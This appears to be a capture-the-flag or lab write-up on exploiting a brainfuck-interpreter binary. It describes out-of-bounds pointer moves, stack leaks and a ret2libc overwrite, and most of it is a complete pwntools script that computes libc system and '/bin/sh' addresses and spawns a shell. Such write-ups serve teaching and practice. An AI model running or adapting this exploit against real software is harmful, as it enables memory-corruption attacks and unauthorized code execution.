## Description
So in this case, our program allocates a 1024 byte stack buffer, and executes a brainfuck interpreter on standard input. It stores a stack pointer that points into the stdin value. Seems quite simple actually. All we need to do is use > to move the pointer out of the memory. Then, we can increment any memory value we want. Now, the difficult part will be getting execution into a region of code. Or will it? 

Since we have control over the pointer using `<` and `>`, and we can print using `.` and write using `+`/`-`, we can basically leak any address we want on the stack. I wrote some primitives to make it easier to read/write to memory, since it’s quite tedious to do normally. 

We also see that the binary has an unusual exit sequence: 

```c
0x565863a6 <+425>: lea esp,[ebp-0xc] 
0x565863a9 <+428>: pop ecx 
0x565863aa <+429>: pop ebx 
0x565863ab <+430>: pop esi 
0x565863ac <+431>: pop ebp 
0x565863ad <+432>: lea esp,[ecx-0x4] 
0x565863b0 <+435>: ret
```
It goes to a return address relative to the value of `ECX`, which is below the normal return address. However, I saw that this contains the same value as the usual return address on the stack, so it’s not really an issue.

Exploit strategy here will be to first leak the stack values, including the saved `ECX` value and the return address. We calculate offsets from the leaked return address to get to libc `system`, and the `”/bin/sh”` string. 

Then, we move our pointer there and overwrite the return address with our new calculated `system` address, and we write the address of `exit` which will execute when system returns, then we will write  `/bin/sh` and `0` after that, in order to provide a clean exit after our shell.  

## Exploit

```python
#!/usr/bin/env python3

from pwn import * 
import sys

DEBUG = '-d' in sys.argv
BIN = '/home/lab05/brainfxxk/target'
GDB = '''
init-pwndbg
#b *main
b *main+362
c
'''


def launch(): 
    if DEBUG: 
        return gdb.debug([BIN], env={}, gdbscript=GDB)
    return process([BIN], env={})


# move pointer right
def r(offset): 
    return b'>'*offset

# move pointer left
def l(offset): 
    return b'<'*offset

# print 32 bit address
def p4(): 
    return b'.>.>.>.>'

def w4(val): 
    # write 4 bytes
    s = b''
    for b in p32(val): 
        s += b'+'*b
        s += b'>'
    return s

def z4(val): 
    # zero 4 bytes
    s = b''
    for b in p32(val): 
        s += b'-'*b
        s += b'>'
    return s

def o4(proc, val): 
    # overwrite 4 bytes with the given value
    # first we need to leak the value
    proc.sendline(p4()+l(4))
    r = proc.recv(4, timeout=0.5)
    dat = unpack(r)
    proc.sendline(z4(dat)+l(4))
    proc.sendline(w4(val))

payload = r(1020) + w4(0xdeadbeef) + l(4)
p = launch()
print(p.recvline())
p.sendline(payload)

# leak the stack 
stack = []
for i in range(10):
    p.sendline(p4())
    x = p.recv(4, timeout=0.5)
    print(hex(unpack(x)))
    stack.append(unpack(x))

ecx = stack[-5]
ebx = stack[-4]
esi = stack[-3]
ebp = stack[-2]
ret = stack[-1]
print('-------------------------')
print(f'ecx: {hex(ecx)}')
print(f'esi: {hex(esi)}')
print(f'return address: {hex(ret)}')

p.sendline(r(12)) # slide the pointer to the start of the actual return address 
execve = ret+0xbe187
system = ret+0x2b777
binsh = ret+0x1a012f
_exit = ret+0x19f17
o4(p, system) # system (/bin/sh)
o4(p, _exit) # return address after execve is done
o4(p, binsh) # argument for system
o4(p, 0x0) # argument for binsh

p.sendline(b']') # now exit the loop to trigger the exploit
p.interactive()

```
